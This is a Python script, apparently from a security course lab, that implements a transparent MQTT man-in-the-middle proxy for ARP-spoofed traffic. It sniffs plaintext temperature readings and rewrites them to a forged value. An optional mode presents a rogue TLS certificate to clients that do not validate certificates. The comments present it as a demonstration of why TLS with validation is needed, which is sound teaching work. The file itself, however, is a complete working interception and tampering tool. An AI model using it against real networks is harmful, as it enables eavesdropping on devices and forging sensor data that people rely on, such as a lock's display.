"""TP4 Part A - step 3: transparent MQTT man-in-the-middle proxy.

Once ARP spoofing redirects the sensor's packets to us, an iptables REDIRECT
rule sends them to this proxy (listening on :8883). The proxy opens its own
connection to the REAL broker and relays bytes both ways -- a classic
intercepting proxy (same idea as mitmproxy's transparent mode).

Because the proxy terminates the TCP connection, it sees every MQTT packet in
clear text (MQTT over 1883 has no encryption). It:
  - SNIFF mode  (MODIFY=0): prints every temperature it reads -> proves the
    attacker can eavesdrop.
  - MITM  mode  (MODIFY=1): rewrites the temperature PUBLISH payload so the
    lock's display shows a forged value (e.g. 21 C -> 80 C).

This only works because the traffic is plaintext. Part A's defense (TLS) makes
the bytes opaque, so this same proxy can no longer read or change them.
"""
import os
import ssl
import json
import socket
import threading

LISTEN_PORT = int(os.environ.get("LISTEN_PORT", "8883"))
BROKER_IP = os.environ.get("BROKER_IP", "172.30.0.10")
BROKER_PORT = int(os.environ.get("BROKER_PORT", "1883"))
MODIFY = os.environ.get("MODIFY", "0") == "1"
FORGED_TEMP = float(os.environ.get("FORGED_TEMP", "80.0"))
TEMP_MARKER = b"temperature"

# TLS-MITM mode: terminate the client's TLS with our ROGUE cert and re-encrypt
# to the broker. This succeeds only against a client that does NOT validate the
# server certificate (Part A step 4b). A validating client rejects the rogue
# cert and the handshake fails -- which is the whole point of the defense.
TLS_MITM = os.environ.get("TLS_MITM", "0") == "1"
ROGUE_CERT = os.environ.get("ROGUE_CERT", "/certs/rogue.crt")
ROGUE_KEY = os.environ.get("ROGUE_KEY", "/certs/rogue.key")


def encode_remaining_length(n):
    out = bytearray()
    while True:
        b = n % 128
        n //= 128
        if n > 0:
            b |= 0x80
        out.append(b)
        if n == 0:
            break
    return bytes(out)


def tamper_publish(data):
    """If `data` is a QoS-0 PUBLISH to the temperature topic, read it and
    (in MITM mode) rewrite temp_c. Returns possibly-modified bytes.
    Falls back to the original bytes on any parse surprise (robust passthrough).
    """
    if not data or (data[0] & 0xF0) != 0x30:   # 0x30 = PUBLISH, QoS 0
        return data
    try:
        # decode the variable-length "remaining length" field
        mult, val, idx = 1, 0, 1
        while True:
            b = data[idx]
            val += (b & 0x7F) * mult
            mult *= 128
            idx += 1
            if not (b & 0x80):
                break
        body = data[idx:idx + val]
        trailing = data[idx + val:]            # any coalesced packet
        tlen = (body[0] << 8) | body[1]
        topic = body[2:2 + tlen]
        payload = body[2 + tlen:]
        if TEMP_MARKER not in topic:
            return data

        reading = json.loads(payload.decode())
        print(f"[mitm] READ temperature in transit: {reading.get('temp_c')} C"
              f" (topic={topic.decode()})", flush=True)
        if not MODIFY:
            return data

        original = reading.get("temp_c")
        reading["temp_c"] = FORGED_TEMP
        new_payload = json.dumps(reading).encode()
        new_body = body[:2 + tlen] + new_payload
        new_packet = bytes([data[0]]) + encode_remaining_length(len(new_body)) \
            + new_body
        print(f"[mitm] TAMPER: {original} C -> {FORGED_TEMP} C", flush=True)
        return new_packet + trailing
    except Exception as e:
        print(f"[mitm] parse fallback ({e}); forwarding unchanged", flush=True)
        return data


def pump(src, dst, transform):
    try:
        while True:
            data = src.recv(4096)
            if not data:
                break
            dst.sendall(transform(data) if transform else data)
    except OSError:
        pass
    finally:
        for s in (src, dst):
            try:
                s.shutdown(socket.SHUT_RDWR)
            except OSError:
                pass


def handle(client):
    if TLS_MITM:
        # Present our rogue certificate to the victim.
        sctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        sctx.load_cert_chain(certfile=ROGUE_CERT, keyfile=ROGUE_KEY)
        try:
            client = sctx.wrap_socket(client, server_side=True)
        except ssl.SSLError as e:
            print(f"[mitm] victim REJECTED rogue cert -> TLS handshake failed:"
                  f" {e}", flush=True)
            client.close()
            return
        # Re-encrypt to the real broker (we don't care to verify it ourselves).
        cctx = ssl.create_default_context()
        cctx.check_hostname = False
        cctx.verify_mode = ssl.CERT_NONE
        raw = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        raw.connect((BROKER_IP, BROKER_PORT))
        upstream = cctx.wrap_socket(raw, server_hostname=BROKER_IP)
    else:
        upstream = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        upstream.connect((BROKER_IP, BROKER_PORT))

    # client -> broker : this is where PUBLISH (sensor data) flows, so tamper here
    threading.Thread(target=pump, args=(client, upstream, tamper_publish),
                     daemon=True).start()
    # broker -> client : relay untouched
    threading.Thread(target=pump, args=(upstream, client, None),
                     daemon=True).start()


def main():
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", LISTEN_PORT))
    srv.listen(16)
    mode = "MITM (rewriting)" if MODIFY else "SNIFF (read-only)"
    print(f"[mitm] proxy on :{LISTEN_PORT} -> broker {BROKER_IP}:{BROKER_PORT}"
          f" | mode={mode}", flush=True)
    while True:
        client, addr = srv.accept()
        print(f"[mitm] intercepted connection from {addr[0]}", flush=True)
        threading.Thread(target=handle, args=(client,), daemon=True).start()


if __name__ == "__main__":
    main()
